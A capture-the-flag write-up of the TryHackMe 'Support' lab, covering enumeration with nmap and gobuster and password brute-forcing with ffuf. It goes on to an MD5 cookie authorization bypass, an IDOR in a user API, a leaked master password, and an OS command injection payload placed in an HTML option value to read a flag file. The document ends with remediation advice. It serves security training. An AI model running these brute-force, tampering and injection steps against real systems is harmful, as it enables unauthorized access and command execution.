# TryHackMe – Support | VAPT Write-up

## 1. About TryHackMe

TryHackMe is an online cybersecurity training platform providing practical labs in penetration testing, ethical hacking, networking, and defensive security.

### Room Overview
- **Room:** Support
- **Difficulty:** Medium
- **Target IP:** 10.49.166.245
- **Operating System:** Linux (Ubuntu)
- **Focus:** Web Application Penetration Testing

### Key Concepts
- Network and Directory Enumeration
- Authentication Testing
- Cookie Manipulation
- IDOR
- Information Disclosure
- Command Injection
- Remote Code Execution (RCE)

---

## 2. Reconnaissance and Enumeration

### 2.1 Network Scanning – Nmap

**Tool:** Nmap

```bash
nmap -sV -sC -p- 10.49.166.245
```

**Findings:**

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 |
| 80 | HTTP | Apache 2.4.58 |

**Observations:**
- SSH was accessible on port 22.
- HTTP was accessible on port 80.
- Apache hosted the Support Operations application.
- The PHP session cookie did not have the HttpOnly flag enabled.

![Nmap Scan Results](images/06-idor-nmap-skins.png)

### 2.2 Directory Enumeration – Gobuster

**Tool:** Gobuster

```bash
gobuster dir -u http://10.49.166.245 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x php,html,txt
```

**Findings:**

The enumeration revealed application resources such as:
- dashboard.php
- api.php
- config.php
- info.php
- includes/
- skins/
- layout/
- js/

![Gobuster Enumeration Results](images/02-it-admin-gobuster.png)

---

## 3. Exploitation and Attack Methodology

### Step 1: Employee Authentication

The application presented an Employee Authentication page.

The following corporate email address was disclosed:

```text
help@support.thm
```

**Tool:** FFUF

```bash
ffuf -w /usr/share/wordlists/rockyou.txt \
-X POST \
-d "email=help@support.thm&password=FUZZ" \
-H "Content-Type: application/x-www-form-urlencoded" \
-u http://10.49.166.245/ \
-fc 200
```

The password parameter was tested using the RockYou wordlist.

![Employee Authentication](images/03-employee-login.png)

![FFUF Password Testing](images/07-ffuf-enumeration.png)

### Step 2: Cookie Manipulation – Authorization Bypass

After authentication, browser Developer Tools were inspected to examine the application's authorization values.

The application used MD5 hashes to represent authorization status.

**MD5 of false:**

```text
68934a3e9455fa72420237eb05902327
```

**MD5 of true:**

```text
b326b5062b2f0e69046810717534cb09
```

Verification command:

```bash
echo -n "true" | md5sum
```

The authorization value was modified to represent an IT user.

After refreshing the application, the IT Administration Panel became accessible.

**Vulnerability:** Client-Side Authorization Bypass.

![MD5 Hash Verification](images/05-md5-hash.png)

![IT Administration Panel](images/02-it-admin-gobuster.png)

### Step 3: Internal User API Enumeration – IDOR

The internal user API was examined after gaining access to the IT Administration Panel.

Initial request:

```http
GET /user/3
```

Response:

```json
{
  "email": "help@support.thm",
  "2FA": false,
  "admin": false
}
```

The user identifier was modified:

```http
GET /user/1
```

The response revealed:

```json
{
  "email": "specialadmin@support.thm",
  "2FA": false,
  "admin": true
}
```

**Observations:**
- Another user's profile could be accessed by modifying the user identifier.
- The administrator's email address was disclosed.
- The API did not adequately enforce object-level authorization.

**Vulnerability:** Insecure Direct Object Reference (IDOR).

![IDOR – Administrator User Information](images/06-idor-nmap-skins.png)

### Step 4: Skin Directory Enumeration

Further examination revealed a theme-selection functionality.

The following directory was accessible:

```text
http://10.49.166.245/skins/
```

The directory listing exposed:

```text
blue.php
default.php
green.php
red.php
```

The application source and theme-selection functionality were inspected to investigate possible file-access weaknesses.

![Skins Directory Enumeration](images/06-idor-nmap-skins.png)

### Step 5: Configuration File Disclosure

Inspection of the application source revealed sensitive configuration information.

```php
<?php

$MASTER_PASSWORD = 'support@123';
$SITE_VER = '1.0';
$SITE_NAME = 'support_portal';

?>
```

**Findings:**
- A master password was stored in the application configuration.
- Sensitive configuration information was exposed.
- The discovered credential was used for further authentication testing.

**Vulnerability:** Sensitive Information Disclosure.

![Configuration File and Master Password](images/08-config-disclosure.png)

### Step 6: Administrator Authentication

The administrator email address discovered through IDOR was:

```text
specialadmin@support.thm
```

The discovered master password was used during further administrator authentication testing.

The application subsequently displayed an Administrator Access Confirmed notification.

The administrator dashboard also displayed the administrator flag.

![Administrator Login](images/09-admin-login.png)

![Administrator Access Confirmed](images/04-admin-access.png)

### Step 7: Identifying Command Injection

After obtaining administrator access, the date-selection functionality in the application footer was examined.

Browser Developer Tools revealed the following HTML option:

```html
<option value="date:id" selected>
    Date
</option>
```

The value was modified to test whether additional commands could be executed.

```html
<option value="date +&quot;%H:%M:%S&quot;; cat /home/ubuntu/user.txt">
    Time
</option>
```

This was used to investigate whether the application passed user-controlled input to an operating system command.

**Vulnerability:** OS Command Injection.

![Date Dropdown HTML Inspection](images/10-command-injection.png)

### Step 8: Command Execution and User Flag Retrieval

The following command was tested through the application's date functionality:

```bash
date +"%H:%M:%S"; cat /home/ubuntu/user.txt
```

The command performs two operations:

1. Displays the current system time.
2. Reads the user flag file.

The successful command execution demonstrated that user-controlled input could influence operating system command execution.

The user flag was located at:

```text
/home/ubuntu/user.txt
```

---

## 4. Vulnerabilities Identified

| Vulnerability | Security Impact |
|---|---|
| Weak Authentication | Password guessing could compromise accounts. |
| Client-Side Authorization | Manipulation of authorization values enabled restricted access. |
| IDOR | Unauthorized access to other users' information. |
| Information Disclosure | Exposure of sensitive configuration and credentials. |
| Insecure File Access | Potential unauthorized access to application files. |
| Command Injection | Operating system command execution. |
| Missing HttpOnly Attribute | Increased session-cookie exposure to client-side scripts. |

---

## 5. Recommended Remediations

1. **Authentication Security:** Implement strong passwords, rate limiting, account lockout, and MFA.
2. **Secure Authorization:** Enforce all privilege checks on the server instead of trusting client-side values.
3. **Prevent IDOR:** Validate object ownership and authorization on every API request.
4. **Prevent Information Disclosure:** Restrict access to configuration files and securely store application secrets.
5. **Secure File Access:** Disable unnecessary directory listing and use strict file-access allowlists.
6. **Prevent Command Injection:** Avoid passing user-controlled input to shell execution functions. Prefer native application functions.
7. **Secure Session Management:** Enable HttpOnly, Secure, and appropriate SameSite cookie attributes.

---

## 6. Conclusion

The TryHackMe Support room demonstrated how multiple web application security weaknesses can be chained to compromise an application.

The assessment began with network and directory enumeration using Nmap and Gobuster. Further testing revealed client-side authorization weaknesses and an IDOR vulnerability in the internal user API.

Sensitive configuration information was subsequently discovered, followed by administrator authentication and testing of the date-selection functionality for command injection.

The exercise highlighted the importance of server-side authorization, secure configuration management, API security, and proper input validation.

**Key Takeaway:** Individual vulnerabilities can have a much greater impact when chained together, potentially resulting in unauthorized administrative access and remote command execution.

### Tools Used
- Nmap
- Gobuster
- FFUF
- Browser Developer Tools
- MD5 Hash Calculator
- Linux Command Line

*All testing was performed within the authorized TryHackMe lab environment.*
